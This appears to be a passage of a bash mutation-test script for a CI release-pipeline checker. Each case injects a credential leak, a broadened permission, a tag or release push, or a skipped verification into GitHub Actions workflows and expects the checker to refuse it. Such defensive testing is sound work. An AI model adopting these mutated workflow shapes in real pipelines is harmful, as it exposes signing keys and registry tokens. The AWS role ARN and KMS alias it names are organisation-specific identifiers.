c c_apkpub  '=DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-publish' 'DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n          GH_TOKEN: ${{ github.token }}\n          OTHER_KEY: ${{ secrets.OTHER_KEY }}\n        run: bash bin/witnessed.sh release-publish' 'release-publish' "AC2 a secret that no row names in the publish step"
c c_hubapk  '=        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' '        env:\n          DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' 'release-apks' "AC2 a registry token in the apk step"
c c_assets  '=      - name: release-assets\n        env:\n          GH_TOKEN: ${{ github.token }}\n' '      - name: release-assets\n' 'release-assets' "AC2 the assets step without its token"
c c_assreg  '=          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-assets' '          GH_TOKEN: ${{ github.token }}\n          DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n        run: bash bin/witnessed.sh release-assets' 'release-assets' "AC2 a registry token in the assets step"
c c_ghsec   '=          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-assets' '          GH_TOKEN: ${{ secrets.OTHER }}\n        run: bash bin/witnessed.sh release-assets' 'whole read' "AC2 GH_TOKEN from another secret"
c c_part    '=DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-publish' 'DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}x\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-publish' 'whole read' "AC2 a credential read in part"
c c_foo     '=        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' '        env:\n          FOO: bar\n        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' 'release-apks' "AC2 an extra variable in the apk step"
# the judge loads the workflow once and refuses a duplicate mapping key: PyYAML keeps the last one, so a
# second env: key would hide the first)
c c_dupapk  '=        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' '        env:\n          FOO: bar\n        env:\n          BAZ: qux\n        run: bash bin/witnessed.sh release-apks bin/release-apks.sh' 'duplicate key' "AC2 a second env key on the apk step is refused, not hidden"
c c_dupver '(  release:\n.*?)\ \ \ \ \ \ \ \ run:\ bash\ bin/witnessed\.sh\ release\-verify\ bin/release\-verify\.sh' '\1        env:\n          FOO: bar\n        env:\n          BAZ: qux\n        run: bash bin/witnessed.sh release-verify bin/release-verify.sh' 'duplicate key' "AC2 a second env key on the release-verify step is refused, not hidden"
# the release job's env is exactly the three federation literals; no step repeats them
c c_sverr '(  release:\n.*?)\ \ \ \ \ \ \ \ run:\ bash\ bin/witnessed\.sh\ release\-verify' '\1        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-verify' release-verify "W1 release-verify repeats AWS_ROLE_ARN as step env"
c c_sverg '(  release:\n.*?)\ \ \ \ \ \ \ \ run:\ bash\ bin/witnessed\.sh\ release\-verify' '\1        env:\n          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-verify' release-verify "W1 release-verify repeats AWS_REGION as step env"
c c_sverk '(  release:\n.*?)\ \ \ \ \ \ \ \ run:\ bash\ bin/witnessed\.sh\ release\-verify' '\1        env:\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-verify' release-verify "W1 release-verify repeats RELEASE_KMS_KEY_REF as step env"
c c_sapkr '=        run: bash bin/witnessed.sh release-apks' '        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-apks' 'release-apks' "W1 release-apks repeats AWS_ROLE_ARN as step env"
c c_sapkg '=        run: bash bin/witnessed.sh release-apks' '        env:\n          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-apks' 'release-apks' "W1 release-apks repeats AWS_REGION as step env"
c c_sapkk '=        run: bash bin/witnessed.sh release-apks' '        env:\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-apks' 'release-apks' "W1 release-apks repeats RELEASE_KMS_KEY_REF as step env"
c c_sposr '=        run: bash bin/witnessed.sh release-postverify' '        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-postverify' 'release-postverify' "W1 release-postverify repeats AWS_ROLE_ARN as step env"
c c_sposg '=        run: bash bin/witnessed.sh release-postverify' '        env:\n          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-postverify' 'release-postverify' "W1 release-postverify repeats AWS_REGION as step env"
c c_sposk '=        run: bash bin/witnessed.sh release-postverify' '        env:\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-postverify' 'release-postverify' "W1 release-postverify repeats RELEASE_KMS_KEY_REF as step env"
c c_spubr '=        run: bash bin/witnessed.sh release-publish' '          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-publish' 'release-publish' "W1 release-publish repeats AWS_ROLE_ARN as step env"
c c_spubg '=        run: bash bin/witnessed.sh release-publish' '          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-publish' 'release-publish' "W1 release-publish repeats AWS_REGION as step env"
c c_spubk '=        run: bash bin/witnessed.sh release-publish' '          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-publish' 'release-publish' "W1 release-publish repeats RELEASE_KMS_KEY_REF as step env"
c c_ssigr '=          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-sign' '          GH_TOKEN: ${{ github.token }}\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-sign' 'release-sign' "W1 release-sign repeats AWS_ROLE_ARN as step env"
c c_ssigg '=          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-sign' '          GH_TOKEN: ${{ github.token }}\n          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-sign' 'release-sign' "W1 release-sign repeats AWS_REGION as step env"
c c_ssigk '=          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-sign' '          GH_TOKEN: ${{ github.token }}\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-sign' 'release-sign' "W1 release-sign repeats RELEASE_KMS_KEY_REF as step env"
# REQ-CHAIN-007-AC2/AC18: only release-publish, release-sign and release-assets receive a credential
c c_apksgh  '=        run: bash bin/witnessed.sh release-apks' '        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-apks' 'release-apks' "AC2 sign-release names GH_TOKEN on release-apks"
c c_sassr '=        run: bash bin/witnessed.sh release-assets' '          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n        run: bash bin/witnessed.sh release-assets' 'release-assets' "W1 release-assets repeats AWS_ROLE_ARN as step env"
c c_sassg '=        run: bash bin/witnessed.sh release-assets' '          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-assets' 'release-assets' "W1 release-assets repeats AWS_REGION as step env"
c c_sassk '=        run: bash bin/witnessed.sh release-assets' '          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witnessed.sh release-assets' 'release-assets' "W1 release-assets repeats RELEASE_KMS_KEY_REF as step env"
c c_fedinst '=      - name: install cosign\n        run: bash bin/install-scanner.sh cosign\n' '      - name: install cosign\n        env:\n          AWS_REGION: us-east-1\n        run: bash bin/install-scanner.sh cosign\n' 'up to release-verify' "W1 a federation entry on a step before release-verify that is not a witnessed one"
c c_fedlate 'run: bash bin/release-candidate-compare.sh candidate.json witness-build/digests.json' 'env:\n          AWS_REGION: us-east-1\n        run: bash bin/release-candidate-compare.sh candidate.json witness-build/digests.json' 'compare job' "W1 a federation entry on the compare job's step (the compare job holds no credential and no federation)"
c c_upenv   '(      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n)(        with:\n          name: witness-release\n          path: \|-)' '\1        env:\n          GH_TOKEN: ${{ github.token }}\n\2' 'only the witnessed' "AC2 an env on an upload step"
c c_pvreg   '=        run: bash bin/witnessed.sh release-postverify' '        env:\n          DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n        run: bash bin/witnessed.sh release-postverify' 'release-postverify' "AC2 (rule 79, rule 66) a registry credential in the post-publish step, which holds no credential at all"
c c_relenv  '=    environment: release\n'                       '    environment: release\n    env:\n      AWS_REGION: us-east-1\n'                                       'must carry no job env' "ruling 1 the release job carries any job env (it holds no KMS role, so not the three entries either)"
# the merge job's one credential is the auditor App's token (REQ-REL-017-AC15)
c c_mgtok   '=          GH_TOKEN: ${{ steps.app-token.outputs.token }}\n' '          GH_TOKEN: ${{ github.token }}\n'                                          'merge job' "AC15 the merge step reads the job token"
c c_mgsec   '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          OTHER: ${{ secrets.OTHER }}\n'                       'secret is read outside the App token step' "AC15 the merge step reads another secret"
c c_mgjenv  '=    environment: release-merge\n' '    environment: release-merge\n    env:\n      X: y\n'                                                                'merge job' "AC15 the merge job carries a job env"
c c_mgdh    '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}\n'  'merge job' "AC15 the merge job holds a registry credential"
c c_mgaws   '=          COMMIT: ${{ github.sha }}\n' '          COMMIT: ${{ github.sha }}\n          AWS_ROLE_ARN: x\n'                                'merge job' "AC15 the merge job names an AWS role (no key, no identity token)"
# ---- AC3: nothing outside the release job and sign-release holds them ---------------------------------------------------------
o() { rm -rf "${work:?}/$1"; cp -r "$work/o" "$work/$1"; python3 - "$work/$1/.github/workflows/$2" "$3" <<'PY'
import sys
open(sys.argv[1], "a").write(sys.argv[2] + "\n")
PY
  expect caught "$5" "$4" others "$work/$1"; }
EXTRA=$'  extra:\n    runs-on: ubuntu-24.04\n'
o o_pkg   main-candidate-rescan.yml $'  other:\n    runs-on: ubuntu-24.04\n    permissions:\n      packages: write\n    steps:\n      - run: echo hi' 'packages write'      "AC3 packages write in a job of main-candidate-rescan.yml that is not the call of release.yml (v0.4 part 2: scan.yml, the caller where this case was made, is gone, so bin/chain-release-shape.py CALLERS names the rescan)"
o o_dh    persona-uat.yml "${EXTRA}    env:"$'\n      DOCKERHUB_TOKEN: x\n    steps:\n      - run: echo hi' 'a release credential' "AC3 a registry credential in persona-uat.yml"
o o_apk   ci.yml "${EXTRA}    env:"$'\n      APK_RELEASE_SIGNING_KEY: x\n    steps:\n      - run: echo hi' 'apk signing key' "AC3 the apk signing key in another workflow"
o o_env   ci.yml  $'  other:\n    runs-on: ubuntu-24.04\n    environment: release\n    steps:\n      - run: echo hi'  'release environment' "AC3 the release environment in ci.yml"
o o_rdh   release.yml "${EXTRA}    env:"$'\n      DOCKERHUB_TOKEN: x\n    steps:\n      - run: echo hi' 'release credential'  "AC3 a job of release.yml other than the release job names a registry credential"
o o_rdhu  release.yml "${EXTRA}    env:"$'\n      DOCKERHUB_USERNAME: x\n    steps:\n      - run: echo hi' 'release credential'  "AC3 a job of release.yml other than the release job names the registry user name"
o o_rapk  release.yml "${EXTRA}    env:"$'\n      APK_RELEASE_SIGNING_KEY: x\n    steps:\n      - run: echo hi' 'release credential'  "AC3 a job of release.yml names the apk signing key"
o o_xenv  release.yml "${EXTRA}    environment: release"$'\n    steps:\n      - run: echo hi' 'only the release job is' "AC3 a second job in the release environment"
o o_xpkg  release.yml "${EXTRA}    permissions:"$'\n      packages: write\n    steps:\n      - run: echo hi' 'only the release job may' "AC3 a second job of release.yml holds packages write"
o o_xcw   release.yml "${EXTRA}    permissions:"$'\n      contents: write\n    steps:\n      - run: echo hi' 'only the release job may' "AC3 a job of release.yml other than release and release-evidence holds contents write"
om() { # om NAME REGEX REPL WORD LABEL   (mutate the release.yml of the other-files fixture)
  if mutate "$work/stage.yml" "$work/$1.yml" "$2" "$3"; then rm -rf "${work:?}/$1"; cp -r "$work/o" "$work/$1"; cp "$work/$1.yml" "$work/$1/.github/workflows/release.yml"; expect caught "$5" "$4" others "$work/$1"; fi; }
om o_wf    '=permissions: {}\njobs'                               'permissions:\n  contents: read\n  packages: write\njobs'                              'workflow level'                       "AC3 release.yml grants packages write at the workflow level"
om o_inh   '=  compare:\n    needs: [verify, build-assemble]\n'    '  compare:\n    secrets: inherit\n    needs: [verify, build-assemble]\n'           'passes secrets'                       "AC3 a job that inherits the secrets"
om o_cp    '=  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n' '  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n      packages: write\n' 'only the release job may' "AC3 the compare job grants packages write (only the release job may)"
om o_relid '=      packages: write\n    steps'                     '      packages: write\n      id-token: write\n    steps'                         'identity token'                       "AC3 (ruling 1) the release job holds an id-token"
om o_vcw   '(  release-verify:\n.*?)contents: read'               '\1contents: write'                                                                    'only the release job may' "AC3 release-verify holds contents write"
om o_vdh   '(  release-verify:\n)'                                '\1    env:\n      DOCKERHUB_TOKEN: x\n'                                         'release credential'                   "AC3 release-verify holds a registry credential"
# REQ-REL-017-AC11: only sign and sign-check are in the environment sign and hold id-token write (live-test-release keeps its own federation)
o o_xsign release.yml "${EXTRA}    environment: sign"$'\n    steps:\n      - run: echo hi' 'only sign, sign-check and sign-tag are' "AC11 a fourth job in the environment sign"
o o_xid   release.yml "${EXTRA}    permissions:"$'\n      id-token: write\n    steps:\n      - run: echo hi' 'id-token write: only sign, sign-check and sign-tag' "AC11 a fourth job of release.yml holds id-token write"
om o_mgid  '=    environment: release-merge\n    permissions:\n      contents: read\n' '    environment: release-merge\n    permissions:\n      contents: read\n      id-token: write\n' 'identity token' "AC11 the merge job holds an identity token"
om o_mgwr  '=    environment: release-merge\n    permissions:\n      contents: read\n' '    environment: release-merge\n    permissions:\n      contents: write\n' 'only the release job may' "AC15 the merge job holds contents write itself"
rm -rf "$work/o_live"; cp -r "$work/o" "$work/o_live"; printf '  live-test-release:\n    runs-on: ubuntu-24.04\n    environment: live-test\n    permissions:\n      id-token: write\n    steps:\n      - run: echo hi\n' >> "$work/o_live/.github/workflows/release.yml"
expect ok "fixture: live-test-release keeps its own id-token (AC11 names it apart: its federation is in the environment live-test)" "" others "$work/o_live"
# ---- AC11: the job graph -----------------------------------------------------------------------------------------------------
gm() { if mutate "$work/release.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" graph "$work/$1.yml"; fi; }
# Sign signs Build's records; Check runs after Build and Sign (sign-check signs Check's record); verify needs nothing and every other job needs it; compare needs EXACTLY verify and build-assemble,
# release-verify needs compare, sign and sign-check, release needs verify, compare, release-verify and hostile-verdict, merge needs release and verify; rebuild-apk (snapshot mode only) needs build-assemble.
gneeds() { # gneeds NAME JOB 'FROM' 'TO' WORD LABEL   (replace the needs line of JOB)
  gm "$1" "=  $2:\n    needs: $3" "  $2:\n    needs: $4" "$5" "$6"; }
gneeds g_cnover   compare '[verify, build-assemble]' '[build-assemble]'                          'compare must need exactly' "AC10 compare does not need verify (no candidate file)"
gneeds g_cnobld   compare '[verify, build-assemble]' '[verify]'                                  'compare must need exactly' "AC10 compare does not need build-assemble (Build's digests)"
gneeds g_cextra   compare '[verify, build-assemble]' '[verify, build-assemble, check]'           'compare must need exactly' "AC10 compare waits for something else"
gneeds g_rvnocmp  release-verify '[compare, sign, sign-check]' '[sign, sign-check]'               'release-verify must need exactly' "AC10 release-verify does not need compare"
gneeds g_rvnosign release-verify '[compare, sign, sign-check]' '[compare, sign-check]'            'release-verify must need exactly' "AC10 release-verify does not need sign (Sign's provenance)"
gneeds g_rvnosc   release-verify '[compare, sign, sign-check]' '[compare, sign]'                  'release-verify must need exactly' "AC10 release-verify does not need sign-check (Check's signed record)"
gneeds g_rvextra  release-verify '[compare, sign, sign-check]' '[compare, sign, sign-check, check]' 'release-verify must need exactly' "AC10 release-verify waits for another job"
gm g_rnone   '=    needs: [verify, compare, release-verify, hostile-verdict]'     '    needs: [verify, release-verify, hostile-verdict]'             'release must need exactly'         "AC10 release does not need compare (it would publish an image that is not the candidate)"
gm g_rnoneed '=    needs: [verify, compare, release-verify, hostile-verdict]'     '    needs: [verify, compare, hostile-verdict]'                    'release must need exactly'         "AC10 release does not need release-verify"
gm g_rnover  '=    needs: [verify, compare, release-verify, hostile-verdict]'     '    needs: [compare, release-verify, hostile-verdict]'            'release must need exactly'         "AC10 release does not need verify"
gm g_rnohv   '=    needs: [verify, compare, release-verify, hostile-verdict]'     '    needs: [verify, compare, release-verify]'                     'release must need exactly'         "REQ-CHAIN-001-AC5 the release job does not need hostile-verdict (it would publish with a red hostile verdict)"
gneeds g_mgnone   merge '[release, verify]' '[release, verify, compare]'                         'merge must need exactly' "AC15 merge waits for something besides release and verify"
gneeds g_mgrel    merge '[release, verify]' '[verify, release-verify]'                            'merge must need exactly' "AC15 merge does not need release (it would merge an unpublished release)"
gneeds g_mgnover  merge '[release, verify]' 'release'                                             'merge must need exactly' "AC15 merge does not need verify (it could not tell a hotfix tag)"
gneeds g_scnochk  sign-check '[build-assemble, check, sign]' '[build-assemble, sign]'             'sign-check must need exactly'      "REL-011 sign-check does not wait for check"
gneeds g_scnobld  sign-check '[build-assemble, check, sign]' '[check, sign]'                      'sign-check must need exactly'      "REL-011 sign-check does not wait for build-assemble"
gneeds g_scextra  sign-check '[build-assemble, check, sign]' '[build-assemble, check, sign, rebuild-assemble]' 'sign-check must need exactly' "REL-011 sign-check also waits for rebuild-assemble (snapshot mode only)"
gneeds g_scnosgn  sign-check '[build-assemble, check, sign]' '[build-assemble, check]'            'sign-check must need exactly'      "REL-011 sign-check does not wait for sign (Sign verifies Build's records first)"
gm g_rbextra '=  rebuild-apk:\n    needs: build-assemble\n'                  '  rebuild-apk:\n    needs: [build-assemble, sign]\n'                          'rebuild-apk must need exactly'     "AC11 (ruling 8) rebuild-apk waits for sign (it needs build-assemble only)"
gm g_rbnone  '=  rebuild-apk:\n    needs: build-assemble\n'                  '  rebuild-apk:\n'                                                          'rebuild-apk must need exactly'     "AC11 (ruling 8) rebuild-apk waits for nothing"
gm g_cknogv  '=  check:\n    needs: [check-govulncheck, build-assemble]' '  check:\n    needs: [build-assemble]'                                  'check must need exactly'           "AC11 (ruling 8) check does not wait for check-govulncheck"
# REQ-REL-017-AC2: verify is the first job and every other job needs it, directly or through the jobs it needs
gm g_vneeds  '=  verify:\n'                                                   '  verify:\n    needs: build-apk\n'                                        'verify must need nothing'          "AC2 verify waits for another job (it is the first)"
gm g_bapk    '=  build-apk:\n    if:'                                  '  build-apk:\n    needs: verify\n    if:'                              'build-apk must need exactly'       "AC2 (amended) build-apk needs verify (verify is skipped in snapshot mode, so GitHub would skip Build too)"
gm g_signnov '=  sign:\n    needs: [build-assemble, compare, scan, verify]'            '  sign:\n    needs: [build-assemble, compare, scan]'                              'sign must need exactly'            "AC2 (amended) sign does not need verify (nothing signs before verify has passed)"
gm g_signnocmp '=  sign:\n    needs: [build-assemble, compare, scan, verify]'  '  sign:\n    needs: [build-assemble, scan, verify]'                          'sign must need compare'            "AC10 sign does not need compare (it would hold the identity token before the release images are proved equal to the candidate)"
gm g_signcmponly '=  sign:\n    needs: [build-assemble, compare, scan, verify]' '  sign:\n    needs: [compare]'                                         'sign must need exactly'            "AC10 sign needs compare only"
gm g_cmpsign '=  compare:\n    needs: [verify, build-assemble]'          '  compare:\n    needs: [verify, build-assemble, sign]'                  'compare must need exactly'         "AC10 compare waits for sign (a needs cycle with sign needing compare)"
gm g_signcmpif '=  compare:\n    needs: [verify, build-assemble]\n'     "  compare:\n    needs: [verify, build-assemble]\n    if: \${{ false }}\n" 'must carry no if'                  "AC10 compare is given an if that skips it (sign would be skipped, or run past it)"
gm g_gvuln   '=  check-govulncheck:\n    needs: verify\n'                      '  check-govulncheck:\n'                                                    'check-govulncheck must need exactly' "AC2 check-govulncheck does not need verify"
gm g_hostile '=  hostile-verify:\n    needs: sign\n'                 '  hostile-verify:\n'                                                       'hostile-verify does not need verify' "AC2 hostile-verify needs nothing, so it starts before verify has passed"
gm g_noverify '=  verify:\n'                                                   '  zzz:\n'                                                                  'no job verify'                     "AC2 there is no job verify"
gm g_bapkif  '=  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || startsWith(github.ref, '"'refs/tags/v'"') }}\n' '  build-apk:\n    if: ${{ !cancelled() && (inputs.mode == '"'snapshot'"' || needs.verify.result == '"'success'"') }}\n' 'status function' "AC2 (amended) the old build-apk gate naming needs.verify"
gm g_bapkif2 '=  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || startsWith(github.ref, '"'refs/tags/v'"') }}\n' '  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || needs.verify.result == '"'success'"' }}\n' 'build-apk must run in snapshot mode or on a version tag' "AC2 (amended) a build-apk gate naming needs.verify"
gm g_bapkif3 '=  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || startsWith(github.ref, '"'refs/tags/v'"') }}\n' '  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || github.event_name == '"'push'"' }}\n' 'build-apk must run in snapshot mode or on a version tag' "AC2 (amended) a build-apk gate that runs on a branch push"
gm g_bapkif4 '=  build-apk:\n    if: ${{ inputs.mode == '"'snapshot'"' || startsWith(github.ref, '"'refs/tags/v'"') }}\n' '  build-apk:\n' 'build-apk must run in snapshot mode or on a version tag' "AC2 (amended) build-apk has no gate (a branch run would build)"
gm g_always  '=  rebuild-apk:\n    needs: build-assemble\n    if: ${{ inputs.mode == '"'snapshot'"' }}\n' "  rebuild-apk:\n    needs: build-assemble\n    if: \${{ always() }}\n" 'status function'  "AC11 rebuild-apk runs even when build failed"
gm g_prom    '(  release:\n    needs: \[verify, compare, release-verify, hostile-verdict\]\n    if: )[^\n]*\n' '\1${{ !cancelled() }}\n'                    'must carry exactly the if'         "AC11 release runs when a predecessor was skipped"
gm g_noif    '(  release:\n    needs: \[verify, compare, release-verify, hostile-verdict\]\n)    if: [^\n]*\n' '\1'                                              'must carry exactly the if'         "AC11 release carries no guard (a branch run would not be refused by its own if)"
gm g_cmpif   '=  compare:\n    needs: [verify, build-assemble]\n'            "  compare:\n    needs: [verify, build-assemble]\n    if: \${{ always() }}\n"  'must carry no if'                  "AC10 compare has an if (a failed verify would not stop it)"
gm g_rvif    '=  release-verify:\n    needs: [compare, sign, sign-check]\n'    "  release-verify:\n    needs: [compare, sign, sign-check]\n    if: \${{ always() }}\n" 'must carry no if'                  "AC11 release-verify has an if (a failed compare job would not stop it)"
gm g_coe     '=  sign:\n    needs: [build-assemble, compare, scan, verify]'                        '  sign:\n    continue-on-error: true\n    needs: [build-assemble, compare, scan, verify]'       'continue-on-error'                 "AC11 sign may fail without stopping release"
gm g_sec     '=  check:\n    needs: [check-govulncheck, build-assemble]\n' '  check:\n    secrets: inherit\n    needs: [check-govulncheck, build-assemble]\n' 'secrets'                          "AC11 check inherits secrets"
gm g_norel   '=  release:\n    needs'                                       '  promotion:\n    needs'                                                   'no job release'                    "AC11 the last job before the signatures named promotion (the ratified name is release, Q9)"
gm g_tag     '=  rebuild-apk:\n    needs: build-assemble'                   '  other:\n    needs: verify\n    runs-on: ubuntu-latest\n    steps:\n      - run: git tag v9.9.9 && git push origin v9.9.9\n  rebuild-apk:\n    needs: build-assemble' 'creates a tag' "AC11 a job of release.yml creates a tag"
# nothing in release.yml cuts a tag or a release: the owner's tag starts the run (the old decide, sign-tag, cut and patch-notes jobs are gone, REQ-REL-017-AC11)
dm() { if mutate "$work/release.yml" "$work/$1.yml" '=  merge:\n    needs: [release, verify]\n    if: ${{ inputs.mode != '"'snapshot'"' && github.event_name == '"'push'"' && startsWith(github.ref, '"'refs/tags/v'"') && startsWith(github.workflow_ref, format('"'{0}/.github/workflows/release.yml@'"', github.repository)) }}\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo hi' "  merge:\n    needs: [release, verify]\n    runs-on: ubuntu-24.04\n    steps:\n      - run: $2"; then expect caught "$4" "$3" graph "$work/$1.yml"; fi; }
dm g_dpush  'git push origin refs/tags/v9.9.9'                                           'creates a tag' "AC11 a job pushing a tag is refused (no job of release.yml creates one)"
dm g_dtag   'git tag v9.9.9'                                                             'creates a tag' "AC11 a job making a tag is refused"
dm g_drefs  'gh api repos/fosterstack/cache/git/refs -f ref=refs/tags/v9.9.9 -f sha=abc' 'creates a tag' "AC11 a job creating a tag through the refs API is refused"
dm g_drel   'gh release create v9.9.9'                                                   'creates a tag' "AC11 a job creating a release is refused"
gm g_tj_chain  '=  build-apk:\n    if:'  '  build-apk:\n    env:\n      X: git push origin refs/tags/v9.9.9\n    if:' 'creates a tag' "AC11 a chain job (build-apk) pushes a tag"
gm g_tj_chain2 '=  sign:\n    needs: [build-assemble, compare, scan, verify]'          '  sign:\n    needs: [build-assemble, compare, scan, verify]\n    env:\n      X: gh release create v9.9.9' 'creates a tag' "AC11 the Sign job makes a release"
# ---- AC4: the order of bin/release-verify.sh ------------------------------------------------------------------------------------
vm() { if mutate "$work/verify.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" verify "$work/$1.sh"; fi; }
vm v_nopol   'python3 -I -B bin/chain-verify.py policy make[^\n]*\n' ''                                                     'commands'           "AC4 the release policy is not made for the tag"
vm v_ref     '--tag "\$GITHUB_REF_NAME"'                     '--ref "$GITHUB_REF"'                                    'not the pinned form' "AC4 the policy made for a ref, not the tag"
vm v_nobuild 'python3 -I -B bin/chain-verify.py stage-start --stage release --previous build[^\n]*\n' ''                     'commands'           "AC4 Build's record is not verified"
vm v_nosign  'python3 -I -B bin/chain-verify.py stage-start --stage release --previous sign[^\n]*\n' ''                      'commands'           "AC4 Sign's provenance is not verified"
vm v_nochk   'python3 -I -B bin/chain-verify.py check-list[^\n]*\n' ''                     'commands'           "AC4 Check's record is not verified"
vm v_nogv    'python3 -I -B bin/chain-verify.py bind-check[^\n]*\n' ''                                                     'commands'           "G the govulncheck stream is not bound to Check's scanners record"
vm v_gvrec   'witness-check/ubuntu-24.04/witness-scanners/scanners-collection.json' 'witness-check/ubuntu-24.04/witness-runtime/runtime-collection.json' 'not the pinned form' "G the stream bound to another Check record than the scanners record"
vm v_gvarm   'witness-check/ubuntu-24.04/witness-scanners' 'witness-check/ubuntu-24.04-arm/witness-scanners'                'not the pinned form' "ruling 7 the stream bound to the arm runner's scanners record (govulncheck runs on ubuntu-24.04 only)"
vm v_gvarmf  '--file check-results/ubuntu-24.04/govulncheck.json' '--file check-results/ubuntu-24.04-arm/govulncheck.json'  'not the pinned form' "ruling 7 the stream read from the arm runner's results"
vm v_gvflat  '--file check-results/ubuntu-24.04/govulncheck.json' '--file check-results/govulncheck.json'                    'not the pinned form' "ruling 7 the stream read from a results folder with no runner in its name"
vm v_gvfile  '--file check-results/ubuntu-24.04/govulncheck.json' '--file check-results/ubuntu-24.04/scan-results.json'                            'not the pinned form' "G bind-check names another file than govulncheck.json"
vm v_gvdig   '--digests witness-build/digests.json --file' '--file'                                                    'not the pinned form' "G the stream bound without Build's digest list"
vm v_gvfirst 'python3 -I -B bin/chain-verify.py check-list[^\n]*\n(python3 -I -B bin/chain-verify.py bind-check[^\n]*\n)' '\1python3 -I -B bin/chain-verify.py check-list --policy policy.json --digests witness-build/digests.json --dir witness-check\n' 'not the pinned form' "G the stream bound before Check's records are listed (rule 69's order)"
# REQ-REL-017-AC10: release-verify checks no Rebuild record and no apk comparison any more; the one Check record is listed as before
RBLINE='python3 -I -B bin/chain-verify.py stage-start --stage release --previous rebuild --record witness-rebuild/rebuild-collection.json --digests witness-build/digests.json --policy policy.json'
APKLINE='python3 -I -B bin/chain-verify.py apk-compare --policy policy.json --record witness-rebuild/rebuild-collection.json --file apk-compare/apk-compare.json --digests witness-build/digests.json --rapk witness-rapk-ubuntu-24.04/rapk-collection.json --build-apk witness-apk-ubuntu-24.04/apk-collection.json'
vm v_rbd     'python3 -I -B bin/chain-verify.py stage-start --stage release --previous sign[^\n]*\n' "\\g<0>$RBLINE\n"          'commands'           "AC10 a Rebuild record is verified (release-verify checks none any more)"
vm v_apkcmp  'python3 -I -B bin/chain-verify.py check-list' "$APKLINE\npython3 -I -B bin/chain-verify.py check-list"      'commands'           "AC10 an apk comparison is verified (release-verify checks none any more)"
vm v_nobind  'python3 -I -B bin/chain-verify.py bind-items[^\n]*\n' ''                                                      'commands'           "AC16 items.json is not bound to Build's record"
vm v_noitems '--items witness-build/items.json'              ''                                                       'not the pinned form' "AC16 bind-items without the items file"
vm v_norek   ' --rekor-entries provenance/provenance.rekor.json' ''                                                      'not the pinned form' "AC4 Sign's provenance without its Rekor entry"
vm v_order   '(python3 -I -B bin/chain-verify\.py bind-items[^\n]*\n)(python3 -I -B bin/chain-verify\.py stage-start --stage release --previous sign[^\n]*\n)' '\2\1' 'not the pinned form' "AC4 the records verified in another order"
